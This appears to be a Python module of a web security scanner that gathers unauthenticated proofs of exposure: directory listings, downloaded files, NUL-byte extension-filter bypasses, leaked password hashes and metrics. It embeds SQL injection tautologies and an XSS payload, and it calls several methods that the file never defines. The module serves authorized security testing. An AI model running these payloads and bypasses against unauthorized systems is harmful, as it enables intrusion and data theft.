"""Cold proof conversion: unauthenticated verifiable proofs from the
discovered surface, bounded and GET-only.

Cold bundle discovery finds hundreds of endpoints but proof stays flat
because capped scanners spend requests on SPA routes and duplicate
shapes, and nobody follows the cheap chains the surface itself offers:

  * robots.txt Disallow entries -> file-download directories ->
    directory listing -> listed sensitive files (incl. the classic
    extension-allowlist bypass: blocked file + NUL + allowed ext);
  * security.txt Policy/Contact references (recorded as chain source;
    the intended-public file itself is never a verified vuln);
  * unauthenticated API collections/config returning sensitive fields
    (excessive data) when the opt-in api_security lane is off -- when
    it is on, its prioritized candidate list covers this and we do not
    duplicate the GETs;
  * Prometheus metrics exposition discovered but not path-probed;
  * stack-trace error disclosure on an unexpected API path;
  * SQLi authentication bypass on a discovered login endpoint
    (wrong-credential control must fail, tautology must issue a
    token/session -- the token itself is never quoted);
  * UNION-based SQLi proof deepening on a discovered search
    parameter: column count from the column-count error oracle with
    NULL fillers (an all-marker row can 500 in the handler when the
    marker lands in a typed column, e.g. JSON text parsed per row,
    even at the correct count), marker/schema expression in a single
    reflecting position, and a credential row-count confirmation
    when the schema shows a users-like table (COUNT(*) only; no
    credential values are ever requested or stored);
  * path-parameter payload reflection on templated API endpoints
    (VERIFIED only for unescaped reflection in HTML; JSON reflection
    is LIKELY, never VERIFIED XSS).

Every VERIFIED finding carries machine-checkable proof with a verbatim
evidence quote inside a captured body snippet. Hard request cap,
no auth headers are ever sent (proof must hold unauthenticated),
destructive routes are refused. No accounts are created: that stays
behind the authorized auth_flow rail.
"""
from __future__ import annotations

import asyncio
import hashlib
import json
import re
import time
from datetime import datetime, timezone
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import (parse_qsl, quote, unquote, urlencode,
                          urljoin, urlparse, urlunparse)

import aiohttp

from ..localhost_resolver import lab_connector
from ..ledger import aiohttp_trace_configs
from ..models import Finding, ScanResult, Severity
from .base import BaseScanner, read_body_capped
from .discovery import (
    endpoint_value_score, is_destructive_path, iter_discovered,
    normalized_shape, prioritize_urls,
)
from .paths import detect_directory_listing

_MAX_REQUESTS = 90
_MAX_FILE_DIRS = 9
_MAX_LISTED_FILES = 12
_MAX_EXPOSURE_URLS = 12
_MAX_ROBOTS_PATHS = 8
_MAX_BODY = 262_144

_FILE_DIR_SEGMENTS = frozenset({
    "ftp", "files", "file", "uploads", "upload", "backup", "backups",
    "documents", "docs", "downloads", "download", "attachments",
    "media", "storage", "archive", "archives", "logs", "log",
})

_LOGIN_SEGMENTS = frozenset({"login", "signin", "sign-in"})
_SQLI_LOGIN_PAYLOADS = ("' OR 1=1--", "' OR '1'='1'--", "' OR 1=1#")
_UNION_MARKER = "wrU7n10n"
# Injection-point shapes, most-embedded first: LIKE '%q%' inside
# double parens, single paren, then a plain quoted string.
_UNION_SHAPES = ("'))", "')", "'")
_REFLECT_PAYLOAD = '<iframe src="javascript:alert(`xss`)">'
_COLUMN_COUNT_RE = re.compile(
    r"(same number of result columns|different number of columns|"
    r"1222|column count)", re.IGNORECASE)

_SENSITIVE_FILE_RE = re.compile(
    r"(confidential|acquisition|backup|vault|secret|private|credential|"
    r"coupon|password|key|token|signature|sigma|terraform|docker|"
    r"blueprint|access\.log|error\.log|audit|\.log|"
    r"\.tf$|\.tfstate|\.kdbx$|\.bak$|\.sql$|\.zip$|\.tar|"
    r"\.ya?ml$|\.json$|\.md$|\.pdf$|\.pyc$|\.env)",
    re.IGNORECASE)

_STACK_RE = re.compile(
    r"(?:at\s+[\w$.<>]+\s+\([^)\n]+:\d+:\d+\)"
    r"|Traceback \(most recent call last\)"
    r"|File \"[^\"]+\", line \d+"
    r"|(?:Sequelize|SQLITE_ERROR|ORA-\d{5}|PSQLException|"
    r"System\.Data\.SqlClient)[^\n]{0,120})")

_METRICS_RE = re.compile(
    r"^# HELP .+\n# TYPE .+\n(?:[a-zA-Z_:][\w:]*(\{[^}]*\})?\s+"
    r"[0-9.eE+-]+\s*$)", re.MULTILINE)


def _ddl_tables(body: str):
    """(table, [column, ...]) per CREATE TABLE in a schema body.

    Paren-balanced: type parameters such as VARCHAR(255) must not
    truncate the column list -- a lazy regex stops at that closing
    paren, before later identity/password columns are seen.
    """
    out = []
    for m in re.finditer(
            r"CREATE TABLE\s+(?:IF NOT EXISTS\s+)?[`\"']?(\w+)"
            r"[`\"']?\s*\(", body, re.IGNORECASE):
        i, depth, quote = m.end(), 1, ""
        while i < len(body) and depth:
            ch = body[i]
            if quote:
                if ch == quote:
                    quote = ""
            elif ch in "'\"`":
                quote = ch
            elif ch == "(":
                depth += 1
            elif ch == ")":
                depth -= 1
            i += 1
        ddl = body[m.end():i - 1]
        parts, cur, depth, quote = [], "", 0, ""
        for ch in ddl:
            if quote:
                cur += ch
                if ch == quote:
                    quote = ""
            elif ch in "'\"`":
                quote, cur = ch, cur + ch
            elif ch == "(":
                depth, cur = depth + 1, cur + ch
            elif ch == ")":
                depth, cur = depth - 1, cur + ch
            elif ch == "," and depth == 0:
                parts.append(cur)
                cur = ""
            else:
                cur += ch
        if cur.strip():
            parts.append(cur)
        cols = []
        for part in parts:
            toks = part.strip(" `\"'").split()
            if toks:
                cols.append(toks[0].strip("`\"'(),"))
        out.append((m.group(1), cols))
    return out


def _quote_snippet(body: str, quote_text: str, width: int = 400) -> str:
    idx = body.find(quote_text)
    if idx < 0:
        return body[:width]
    start = max(0, idx - 120)
    return body[start:idx + len(quote_text) + width]


class ColdProofScanner(BaseScanner):
    """Bounded unauthenticated proof conversion from discovered surface."""

    @property
    def name(self) -> str:
        return "cold_proof"

    @property
    def description(self) -> str:
        return ("Unauthenticated cold proofs: robots/security chains, "
                "exposed file dirs, excessive data, metrics, error "
                "disclosure (bounded GET-only)")

    def scan(self) -> ScanResult:
        start = time.time()
        self._requests = 0
        target = self._get_target_url()
        if not target:
            return self._build_result(start, requests_sent=0)
        try:
            self._run_coro_sync(self._run(target))
        except Exception as exc:
            self._log(f"Cold proof scanner error: {exc}")
        return self._build_result(
            start, requests_sent=getattr(self, "_requests", 0))

    # -- HTTP (unauthenticated by construction) ---------------------------

    async def _get(self, session, url: str) -> Tuple[int, str, str]:
        if getattr(self, "_requests", 0) >= _MAX_REQUESTS:
            return 0, "", ""
        if is_destructive_path(url):
            return 0, "", ""
        self._requests += 1
        delay = float(getattr(self._settings, "delay", 0.0) or 0.0)
        if delay > 0:
            await asyncio.sleep(delay)
        try:
            async with session.get(
                    url, proxy=self._get_proxy(),
                    allow_redirects=False) as resp:
                raw = await read_body_capped(resp, _MAX_BODY)
                return (resp.status,
                        raw.decode("utf-8", errors="ignore"),
                        (resp.headers.get("Content-Type", "") or ""))
        except (aiohttp.ClientError, asyncio.TimeoutError, OSError):
            return 0, "", ""

    async def _get_headers(self, session, url: str):
        """GET returning (status, headers-dict, body); cap + rails as _get."""
        if getattr(self, "_requests", 0) >= _MAX_REQUESTS:
            return 0, {}, ""
        if is_destructive_path(url):
            return 0, {}, ""
        self._requests += 1
        delay = float(getattr(self._settings, "delay", 0.0) or 0.0)
        if delay > 0:
            await asyncio.sleep(delay)
        try:
            async with session.get(
                    url, proxy=self._get_proxy(),
                    allow_redirects=False) as resp:
                raw = await read_body_capped(resp, _MAX_BODY)
                return (resp.status,
                        {k.lower(): v for k, v in resp.headers.items()},
                        raw.decode("utf-8", errors="ignore"))
        except (aiohttp.ClientError, asyncio.TimeoutError, OSError):
            return 0, {}, ""

    async def _post_json(self, session, url: str,
                         payload: Dict[str, Any]
                         ) -> Tuple[int, str, Dict[str, str]]:
        if getattr(self, "_requests", 0) >= _MAX_REQUESTS:
            return 0, "", {}
        if is_destructive_path(url):
            return 0, "", {}
        self._requests += 1
        delay = float(getattr(self._settings, "delay", 0.0) or 0.0)
        if delay > 0:
            await asyncio.sleep(delay)
        try:
            async with session.post(
                    url, json=payload, proxy=self._get_proxy(),
                    allow_redirects=False) as resp:
                raw = await resp.content.read(_MAX_BODY)
                return (resp.status,
                        raw.decode("utf-8", errors="ignore"),
                        {k.lower(): v for k, v in resp.headers.items()})
        except (aiohttp.ClientError, asyncio.TimeoutError, OSError):
            return 0, "", {}

    def _proof(self, url: str, status: int, body: str, quote_text: str,
               delta: str, extra: Dict[str, Any] = None,
               snippet: str = None, method: str = "GET"
               ) -> Dict[str, Any]:
        proof = {
            "validator": "cold_proof",
            "verified_at": datetime.now(timezone.utc).isoformat(),
            "request": {"method": method, "url": url,
                        "authenticated": False},
            "response": {
                "status": status,
                "body_hash": hashlib.sha256(
                    body.encode("utf-8", "ignore")).hexdigest(),
                "body_snippet": snippet if snippet is not None
                else _quote_snippet(body, quote_text),
                "content_length": len(body),
            },
            "observed_delta": delta,
            "evidence_quote": quote_text,
        }
        if extra:
            proof["extra"] = extra
        return proof

    # -- main --------------------------------------------------------------

    async def _run(self, target: str) -> None:
        parsed = urlparse(target)
        origin = f"{parsed.scheme}://{parsed.netloc}"
        discovered = iter_discovered(self._recon, target)
        meta_by_url = {e["url"]: e for e in discovered}
        urls = [e["url"] for e in discovered
                if e.get("method", "GET") == "GET"
                and "{" not in e["url"] and "${" not in e["url"]
                and urlparse(e["url"]).netloc == parsed.netloc]

        headers = {k: v for k, v in self._build_headers().items()
                   if k.lower() not in ("authorization", "cookie")}
        timeout = aiohttp.ClientTimeout(
            total=min(float(getattr(self._settings, "timeout", 15) or 15),
                      15.0))
        async with aiohttp.ClientSession(trust_env=True, 
                cookie_jar=aiohttp.CookieJar(unsafe=True),
                trace_configs=aiohttp_trace_configs(),
                timeout=timeout, connector=lab_connector(),
                headers=headers) as session:
            robots_paths = await self._robots_chain(session, origin)
            await self._security_chain(session, origin)
            await self._csaf_chain(session, origin)
            await self._file_dirs(session, origin, urls, robots_paths)
            await self._metrics(session, origin, urls)
            await self._encoded_media_paths(session, origin, urls)
            if not getattr(self._settings, "scan_api_security", False):
                await self._excessive_data(session, urls, meta_by_url)
            await self._login_sqli(session, discovered, parsed.netloc)
            await self._union_sqli(session, discovered, parsed.netloc)
            await self._path_reflection(session, discovered,
                                         parsed.netloc)
            await self._redirect_allowlist(session, discovered)
            await self._error_disclosure(session, origin, urls)

    async def _robots_chain(self, session, origin: str) -> List[str]:
        status, body, _ct = await self._get(session, origin + "/robots.txt")
        paths: List[str] = []
        if status != 200 or "disallow" not in body.lower():
            return paths
        for line in body.splitlines():
            m = re.match(r"\s*Disallow:\s*(\S+)", line, re.IGNORECASE)
            if not m:
                continue
            path = m.group(1).strip()
            if not path.startswith("/") or "*" in path or path == "/":
                continue
            if path not in paths:
                paths.append(path)
            if len(paths) >= _MAX_ROBOTS_PATHS:
                break
        self._robots_paths = paths
        return paths

    async def _security_chain(self, session, origin: str) -> None:
        # Intended-public: never a finding by itself. Follow a
        # same-origin Policy reference once so the chain is exercised
        # and recorded; only sensitive content there would matter and
        # that is judged by the file-dir/exposure steps, not here.
        status, body, _ct = await self._get(
            session, origin + "/.well-known/security.txt")
        if status != 200:
            return
        self._security_txt = body[:2000]
        m = re.search(r"^Policy:\s*(\S+)", body, re.MULTILINE)
        if m:
            ref = urljoin(origin + "/", m.group(1))
            if urlparse(ref).netloc == urlparse(origin).netloc:
                await self._get(session, ref)

    async def _csaf_chain(self, session, origin: str) -> None:
        """CSAF advisory follow-through from provider metadata.

        /.well-known/csaf/provider-metadata.json names distribution
        directories; follow directory_url (path rebased onto the
        target origin -- metadata often carries a stale canonical
        host), read index.txt, and fetch the advisory documents it
        lists (bounded). The finding inventories the observed
        advisory ids / CVEs the target publishes about itself.
        """
        status, body, _ct = await self._get(
            session, origin + "/.well-known/csaf/provider-metadata.json")
        if status != 200:
            return
        try:
            meta = json.loads(body)
        except ValueError:
            return
        if not isinstance(meta, dict):
            return
        dir_paths = []
        for dist in meta.get("distributions") or []:
            if isinstance(dist, dict) and dist.get("directory_url"):
                path = urlparse(str(dist["directory_url"])).path
                if path and path not in dir_paths:
                    dir_paths.append(path if path.endswith("/")
                                     else path + "/")
        if not dir_paths:
            dir_paths = ["/.well-known/csaf/"]
        advisories = []
        for dir_path in dir_paths[:2]:
            idx_status, idx_body, _ = await self._get(
                session, origin + dir_path + "index.txt")
            entries = []
            if idx_status == 200:
                entries = [ln.strip() for ln in idx_body.splitlines()
                           if ln.strip().endswith(".json")]
            if not entries:
                list_status, list_body, _ = await self._get(
                    session, origin + dir_path)
                if list_status == 200:
                    entries = [h for h in re.findall(
                        r'href=["\']([^"\']+\.json)["\']', list_body)
                        if "provider-metadata" not in h]
            for entry in entries[:5]:
                adv_url = urljoin(origin + dir_path, entry)
                if urlparse(adv_url).netloc != urlparse(origin).netloc:
                    continue
                adv_status, adv_body, _ = await self._get(
                    session, adv_url)
                if adv_status != 200 or not adv_body.strip():
                    continue
                title = ident = ""
                try:
                    doc = json.loads(adv_body)
                    document = doc.get("document") or {}
                    title = str(document.get("title") or "")
                    ident = str((document.get("tracking") or {})
                                .get("id") or "")
                except ValueError:
                    m = re.search(r'"title"\s*:\s*"([^"]+)"', adv_body)
                    title = m.group(1) if m else ""
                cves = sorted(set(re.findall(
                    r"CVE-\d{4}-\d{4,}", adv_body)))
                advisories.append({
                    "url": adv_url, "title": title, "id": ident,
                    "cves": cves, "bytes": len(adv_body),
                    "quote": (title or ident or
                              (cves[0] if cves else entry))[:120],
                    "body": adv_body,
                })
        if not advisories:
            return
        listing = "; ".join(
            (a["id"] or a["title"] or a["url"].rsplit("/", 1)[-1])
            + (f" ({', '.join(a['cves'])})" if a["cves"] else "")
            for a in advisories)
        first = advisories[0]
        self._add_finding(Finding(
            severity=Severity.LOW, category="cold_proof",
            title="Security advisories exposed via CSAF provider "
                  "metadata: /.well-known/csaf/",
            description=(
                "CSAF provider metadata publishes advisory "
                "documents for this target; following the "
                "distribution directory and its index retrieved "
                f"{len(advisories)} advisor"
                f"{'y' if len(advisories) == 1 else 'ies'}: "
                f"{listing}. Cross-check the named components/"
                "CVEs against the deployed versions."),
            evidence=(
                f"GET /.well-known/csaf/provider-metadata.json -> "
                f"200\nGET {first['url']} -> 200 "
                f"({first['bytes']} bytes): {first['quote']}"),
            url=first["url"], confidence="VERIFIED",
            remediation="Keep CSAF advisories accurate and ensure "
                        "named vulnerabilities are patched; remove "
                        "the metadata if advisories are not meant "
                        "to be public.",
            metadata={
                "cwe": "CWE-200", "chain_source": "csaf",
                "advisories": [
                    {k: a[k] for k in ("url", "title", "id", "cves")}
                    for a in advisories],
                "proof": self._proof(
                    first["url"], 200, first["body"], first["quote"],
                    "Provider metadata -> distribution index -> "
                    "advisory document retrieved unauthenticated.",
                    {"chain_source": "csaf",
                     "advisory_count": len(advisories)}),
                "proof_attached": True,
            }))

    async def _file_dirs(self, session, origin, urls, robots_paths):
        candidates: List[Tuple[str, str]] = []  # (url, source)
        seen_shapes = set()

        def _add(url: str, source: str):
            shape = normalized_shape(url)
            if shape in seen_shapes:
                return
            seen_shapes.add(shape)
            candidates.append((url, source))

        for path in robots_paths:
            _add(urljoin(origin + "/", path.lstrip("/")), "robots.txt")
        # Well-known file/log directories: probed even when no
        # crawl/robots reference disclosed them (bounded, GET-only,
        # listing-gated before any file is fetched).
        for path in ("/support/logs/", "/logs/", "/ftp/", "/files/"):
            _add(origin + path, "well-known")
        for url in prioritize_urls(urls):
            segs = [s.lower() for s in urlparse(url).path.split("/") if s]
            if any(s in _FILE_DIR_SEGMENTS for s in segs):
                _add(url, "discovered")
        for url, source in candidates[:_MAX_FILE_DIRS]:
            status, body, ct = await self._get(session, url)
            if status != 200:
                continue
            snippet = detect_directory_listing(body)
            if snippet:
                quote_text = snippet[:120]
                if quote_text not in body:
                    # Snippet is whitespace-normalized; quote the raw
                    # listing title instead for the receipt gate.
                    m = re.search(r"listing directory [^<]+|Index of [^<]+",
                                  body, re.IGNORECASE)
                    quote_text = m.group(0) if m else body[:60]
                self._add_finding(Finding(
                    severity=Severity.MEDIUM, category="cold_proof",
                    title=f"Directory Listing Enabled: {urlparse(url).path}",
                    description=(
                        "Unauthenticated directory listing exposes the "
                        f"file inventory at {url}"
                        + (" (path disclosed by robots.txt Disallow)"
                           if source == "robots.txt" else "")),
                    evidence=f"GET {url} -> 200 listing: {snippet}",
                    url=url, confidence="VERIFIED",
                    remediation="Disable directory listing/autoindex and "
                                "require authentication for file areas.",
                    metadata={
                        "cwe": "CWE-548", "chain_source": source,
                        "robots_disallow": source == "robots.txt",
                        "proof": self._proof(
                            url, status, body, quote_text,
                            "Unauthenticated GET returned a directory "
                            "listing distinct from a soft-404.",
                            {"chain_source": source}),
                        "proof_attached": True,
                    }))
                await self._listed_files(session, url, body, source)
            elif source == "robots.txt" and body.strip() and \
                    "<html" not in body[:200].lower():
                # Disallowed path serving non-HTML content directly.
                first = next((ln.strip() for ln in body.splitlines()
                              if ln.strip()), body[:60])
                self._add_finding(Finding(
                    severity=Severity.MEDIUM, category="cold_proof",
                    title=f"Robots-Disallowed Path Exposed: "
                          f"{urlparse(url).path}",
                    description="robots.txt Disallow path serves content "
                                "unauthenticated.",
                    evidence=f"GET {url} -> 200 ({len(body)} bytes)",
                    url=url, confidence="VERIFIED",
                    remediation="Require authentication; robots.txt is "
                                "not access control.",
                    metadata={
                        "cwe": "CWE-200", "chain_source": "robots.txt",
                        "proof": self._proof(
                            url, status, body, first[:120],
                            "Disallowed path returned content without "
                            "authentication.", {"chain_source": "robots.txt"}),
                        "proof_attached": True,
                    }))

    async def _listed_files(self, session, dir_url, listing_body, source,
                            depth: int = 0):
        hrefs = re.findall(r'href=["\']([^"\']+)["\']', listing_body)
        files: List[str] = []
        subdirs: List[str] = []
        dir_path = urlparse(dir_url).path.rstrip("/") + "/"
        for href in hrefs:
            # serve-index emits origin-relative hrefs without the
            # leading slash ("ftp/file.md"); plain relative hrefs
            # resolve against the directory. Try both, keep the one
            # that lands directly inside the listed directory.
            full = urljoin(dir_url.rstrip("/") + "/", href)
            alt = urljoin(dir_url, "/" + href.lstrip("/"))
            for cand in (full, alt):
                cp = urlparse(cand)
                if cp.path.startswith(dir_path) and \
                        "/" not in cp.path[len(dir_path):]:
                    full = cand
                    break
            p = urlparse(full)
            if p.netloc != urlparse(dir_url).netloc:
                continue
            if not p.path.startswith(dir_path):
                continue
            name = p.path[len(dir_path):]
            if not name or "/" in name.rstrip("/") or \
                    name in ("..", "."):
                continue
            # Extensionless entries are subdirectory candidates:
            # follow one level (quarantine/archive style folders
            # hide the interesting files from the top listing).
            if "." not in name.rstrip("/"):
                sub = full.rstrip("/") + "/"
                if sub not in subdirs:
                    subdirs.append(sub)
                continue
            if full not in files:
                files.append(full)
        files.sort(key=lambda u: (0 if _SENSITIVE_FILE_RE.search(u) else 1,
                                  u))
        allowed_ext = ".md"
        for file_url in files[:_MAX_LISTED_FILES]:
            status, body, _ct = await self._get(session, file_url)
            name = unquote(urlparse(file_url).path.rsplit("/", 1)[-1])
            if status == 200 and body.strip() and \
                    "<html" not in body[:200].lower():
                ext = "." + name.rsplit(".", 1)[-1] if "." in name else ""
                if ext:
                    allowed_ext = ext
                first = next((ln.strip() for ln in body.splitlines()
                              if ln.strip()), name)
                self._add_finding(Finding(
                    severity=Severity.HIGH, category="cold_proof",
                    title=f"Exposed File Download: {name}",
                    description=(
                        f"Unauthenticated download of {name} from a "
                        "listed file directory"
                        + (" disclosed by robots.txt" if
                           source == "robots.txt" else "")),
                    evidence=f"GET {file_url} -> 200 ({len(body)} bytes): "
                             f"{first[:120]}",
                    url=file_url, confidence="VERIFIED",
                    remediation="Require authentication for file "
                                "downloads; remove sensitive files from "
                                "web-accessible directories.",
                    metadata={
                        "cwe": "CWE-200", "chain_source": source,
                        "proof": self._proof(
                            file_url, status, body, first[:120],
                            "Listed file downloaded without "
                            "authentication.", {"chain_source": source}),
                        "proof_attached": True,
                    }))
                continue
            if status in (400, 401, 403, 404):
                # Extension-allowlist bypass: blocked file + NUL +
                # an extension the filter allows. Generic classic;
                # one bounded attempt per listed file.
                # Single- and double-encoded NUL variants: some
                # stacks decode once before the extension check and
                # again before opening the file.
                bypass = ""
                b_status, b_body = 0, ""
                for suffix in (quote("\x00" + allowed_ext, safe=""),
                               "%2500" + allowed_ext):
                    bypass = file_url + suffix
                    b_status, b_body, _bct = await self._get(
                        session, bypass)
                    if b_status == 200 and b_body.strip() and \
                            "<html" not in b_body[:200].lower():
                        break
                if b_status == 200 and b_body.strip() and \
                        "<html" not in b_body[:200].lower():
                    first = next((ln.strip() for ln in b_body.splitlines()
                                  if ln.strip()), name)
                    self._add_finding(Finding(
                        severity=Severity.HIGH, category="cold_proof",
                        title=f"Exposed File Download (extension-filter "
                              f"bypass): {name}",
                        description=(
                            f"{name} is blocked directly (HTTP {status}) "
                            "but downloads unauthenticated with a NUL "
                            f"byte + allowed extension ({allowed_ext}) "
                            "appended, bypassing the extension allowlist."),
                        evidence=f"GET {file_url} -> {status}; "
                                 f"GET {name}%00{allowed_ext} -> 200 "
                                 f"({len(b_body)} bytes): {first[:120]}",
                        url=bypass, confidence="VERIFIED",
                        remediation="Validate the resolved filename, "
                                    "reject NUL/control bytes, and "
                                    "require authentication.",
                        metadata={
                            "cwe": "CWE-434", "chain_source": source,
                            "direct_status": status,
                            "proof": self._proof(
                                bypass, b_status, b_body, first[:120],
                                f"Direct GET HTTP {status}; NUL+"
                                f"{allowed_ext} GET HTTP 200 with file "
                                "content.", {"chain_source": source}),
                            "proof_attached": True,
                        }))
        if depth < 1:
            for sub in subdirs[:2]:
                s_status, s_body, _sct = await self._get(session, sub)
                if s_status == 200 and detect_directory_listing(s_body):
                    await self._listed_files(
                        session, sub, s_body, source, depth=depth + 1)

    async def _encoded_media_paths(self, session, origin, urls):
        """Media-collection follow-through, unauthenticated.

        Collections that return user media (memories/photos/gallery/
        attachments shapes) often embed two things scanners miss:
        file paths whose names contain fragment/query-reserved
        characters (``#``, ``?``, spaces, non-ASCII) -- only
        retrievable percent-encoded, a naive fetch truncates at the
        fragment -- and nested user objects carrying unmasked
        password hashes. Both are verified with bounded GETs; hash
        values are counted, never quoted.
        """
        media_segs = {"memories", "photos", "photo", "media",
                      "gallery", "images", "image", "attachments",
                      "uploads", "files"}
        candidates = []
        seen = set()
        for url in urls:
            path = urlparse(url).path
            if path in seen or "{" in path:
                continue
            segs = [s.lower() for s in path.split("/") if s]
            if not any(s in media_segs for s in segs):
                continue
            seen.add(path)
            candidates.append(url)
        hash_re = re.compile(
            r"^(?:[0-9a-f]{32}|[0-9a-f]{40}|[0-9a-f]{64}|"
            r"[0-9a-f]{128}|\$2[aby]\$\d{2}\$.{53}|"
            r"\$argon2\w+\$.+)$", re.IGNORECASE)
        media_key_re = re.compile(
            r"image|photo|file|path|src|url|attachment|avatar",
            re.IGNORECASE)
        fetched = 0
        for url in candidates[:4]:
            status, body, _ct = await self._get(session, url)
            if status != 200 or not body.strip().startswith(("{", "[")):
                continue
            try:
                data = json.loads(body)
            except (ValueError, TypeError):
                continue
            hash_fields: List[str] = []
            media_paths: List[str] = []

            def walk(node, trail=""):
                if isinstance(node, dict):
                    for key, value in node.items():
                        low = str(key).lower()
                        if isinstance(value, str) and low in (
                                "password", "passwd", "pwd",
                                "passwordhash", "password_hash",
                                "hash") and hash_re.match(value):
                            hash_fields.append(f"{trail}.{key}")
                        elif isinstance(value, str) and \
                                media_key_re.search(low) and \
                                re.search(r"\.\w{2,5}$",
                                          value.split("?")[0]) and \
                                (any(c in value for c in "#? ")
                                 or any(ord(c) > 127
                                        for c in value)):
                            if value not in media_paths:
                                media_paths.append(value)
                        walk(value, f"{trail}.{key}")
                elif isinstance(node, list):
                    for item in node[:50]:
                        walk(item, trail + "[]")

            walk(data)
            path = urlparse(url).path
            if hash_fields:
                raw_field = hash_fields[0].split(".")[-1]
                self._add_finding(Finding(
                    severity=Severity.HIGH, category="cold_proof",
                    title=f"Password hashes exposed in "
                          f"unauthenticated API response: {path}",
                    description=(
                        f"GET {path} without authentication returns "
                        f"{len(hash_fields)} unmasked password hash "
                        f"value(s) in nested user objects "
                        f"({', '.join(hash_fields[:5])}). Values are "
                        "redacted in this report and were not used. "
                        "Exposed hashes enable offline cracking."),
                    evidence=f"GET {url} -> 200 JSON with "
                             f"{len(hash_fields)} hash-shaped "
                             f"{raw_field} value(s) (redacted)",
                    url=url, confidence="VERIFIED",
                    remediation="Never serialize credential material; "
                                "use response DTO allowlists that "
                                "exclude password/hash fields.",
                    metadata={
                        "cwe": "CWE-359",
                        "hash_field_count": len(hash_fields),
                        "proof": self._proof(
                            url, status, body, f'"{raw_field}"',
                            "Hash-shaped password values present "
                            "unmasked in unauthenticated JSON "
                            "(values redacted).",
                            {"hash_field_count": len(hash_fields)},
                            snippet=f'"{raw_field}": "<redacted>"'),
                        "proof_attached": True,
                    }))
            for media in media_paths:
                if fetched >= 4:
                    break
                if media.startswith(("http://", "https://")):
                    mp = urlparse(media)
                    if f"{mp.scheme}://{mp.netloc}" != origin:
                        continue
                    rel = mp.path.lstrip("/")
                else:
                    rel = media.lstrip("/")
                if ".." in rel.split("/"):
                    continue
                encoded = origin + "/" + quote(rel, safe="/")
                fetched += 1
                m_status, m_body, m_ct = await self._get(
                    session, encoded)
                name = unquote(rel.rsplit("/", 1)[-1])
                if m_status != 200 or len(m_body) < 20 or \
                        "<html" in m_body[:200].lower():
                    continue
                if not (m_ct.startswith(("image/", "application/pdf",
                                         "application/octet-stream",
                                         "video/", "audio/"))):
                    continue
                self._add_finding(Finding(
                    severity=Severity.LOW, category="cold_proof",
                    title=f"User media with reserved characters "
                          f"retrievable via percent-encoding: {name}",
                    description=(
                        f"The unauthenticated collection {path} "
                        f"discloses a user-media path whose filename "
                        f"contains fragment/query-reserved or "
                        f"non-ASCII characters ({name}); a naive "
                        "fetch truncates at the fragment, but the "
                        "percent-encoded URL downloads the file "
                        f"without authentication ({m_ct}, "
                        f"{len(m_body)} bytes). User-uploaded media "
                        "is publicly retrievable."),
                    evidence=f"GET {path} -> 200 (media path with "
                             f"reserved chars)\nGET encoded media "
                             f"path -> 200 {m_ct} ({len(m_body)} "
                             "bytes)",
                    url=encoded, confidence="VERIFIED",
                    remediation="Require authentication/authorization "
                                "for user-uploaded media, or serve "
                                "it via unguessable signed URLs.",
                    metadata={
                        "cwe": "CWE-200",
                        "proof": self._proof(
                            encoded, m_status, m_body,
                            m_ct.split(";")[0],
                            "Percent-encoded media path downloaded "
                            "unauthenticated.",
                            {"collection_path": path,
                             "content_type": m_ct},
                            snippet=f"Content-Type: {m_ct}; "
                                    f"{len(m_body)} bytes; "
                                    f"filename {name}"),
                        "proof_attached": True,
                    }))

    async def _metrics(self, session, origin, urls):
        # Paths scanner + exposed-files validator own /metrics when a
        # paths finding exists; only fetch here when discovery found a
        # metrics endpoint that was never path-probed.
        paths_titles = set()
        for sr in getattr(self._recon, "scan_results", []) or []:
            for f in getattr(sr, "findings", []) or []:
                if getattr(f, "category", "") == "paths":
                    paths_titles.add(urlparse(f.url or "").path.rstrip("/"))
        for url in urls:
            path = urlparse(url).path.rstrip("/")
            if not (path.endswith("/metrics") or path == "/metrics"):
                continue
            if path in paths_titles:
                return
            status, body, _ct = await self._get(session, url)
            if status == 200 and _METRICS_RE.search(body):
                m = re.search(r"# HELP [^\n]+", body)
                quote_text = m.group(0) if m else "# HELP"
                self._add_finding(Finding(
                    severity=Severity.MEDIUM, category="cold_proof",
                    title=f"Exposed Prometheus Metrics: {path}",
                    description="Unauthenticated Prometheus metrics "
                                "exposition leaks process/runtime "
                                "telemetry.",
                    evidence=f"GET {url} -> 200 metrics exposition",
                    url=url, confidence="VERIFIED",
                    remediation="Require authentication or bind metrics "
                                "to a private interface.",
                    metadata={
                        "cwe": "CWE-200",
                        "proof": self._proof(
                            url, status, body, quote_text,
                            "HELP/TYPE + sample lines returned without "
                            "authentication."),
                        "proof_attached": True,
                    }))
            return

    async def _excessive_data(self, session, urls, meta_by_url):
        from .api_security import analyze_json_exposure

        ranked = prioritize_urls(urls, meta_by_url)
        api_urls = [u for u in ranked
                    if endpoint_value_score(u, meta_by_url.get(u)) >= 40
                    and "search" not in urlparse(u).path.lower()]
        for url in api_urls[:_MAX_EXPOSURE_URLS]:
            status, body, ct = await self._get(session, url)
            if status != 200 or not body.strip().startswith(("{", "[")):
                continue
            try:
                data = json.loads(body)
            except (ValueError, TypeError):
                continue
            analysis = analyze_json_exposure(data)
            high = analysis["high_fields"]
            bulk = analysis["bulk_pii_fields"]
            internal = analysis["internal_fields"]
            if not (high or bulk or internal):
                continue
            fields = high + internal + [f"[]{f}" for f in bulk]
            # Verbatim quote: a field name as it appears in the body.
            raw_field = (high or internal or bulk)[0].split(".")[-1]
            raw_field = raw_field.strip("[]")
            quote_text = f'"{raw_field}"' if f'"{raw_field}"' in body \
                else raw_field
            verified = bool(high)
            self._add_finding(Finding(
                severity=Severity.HIGH if high else Severity.MEDIUM,
                category="cold_proof",
                title=f"Excessive Data Exposure: {urlparse(url).path}",
                description=(
                    "Unauthenticated API response exposes sensitive "
                    f"fields: {', '.join(fields[:10])} "
                    f"({analysis['record_count']} records). Values "
                    "redacted in evidence."),
                evidence=f"GET {url} -> 200 JSON exposing fields "
                         f"{fields[:10]} (values redacted)",
                url=url,
                confidence="VERIFIED" if verified else "LIKELY",
                remediation="Use response DTO allowlists; never "
                            "serialize credentials/hashes/secrets or "
                            "unnecessary PII.",
                metadata={
                    "cwe": "CWE-213", "exposed_fields": fields,
                    "record_count": analysis["record_count"],
                    "proof": self._proof(
                        url, status, body, quote_text,
                        "Sensitive field names present with unmasked "
                        "values in unauthenticated JSON (values "
                        "redacted from this report).",
                        {"exposed_fields": fields[:20]},
                        snippet=", ".join(
                            f'"{f.split(".")[-1].strip("[]")}"'
                            f': "<redacted>"' for f in fields[:10])),
                    "proof_attached": True,
                }))

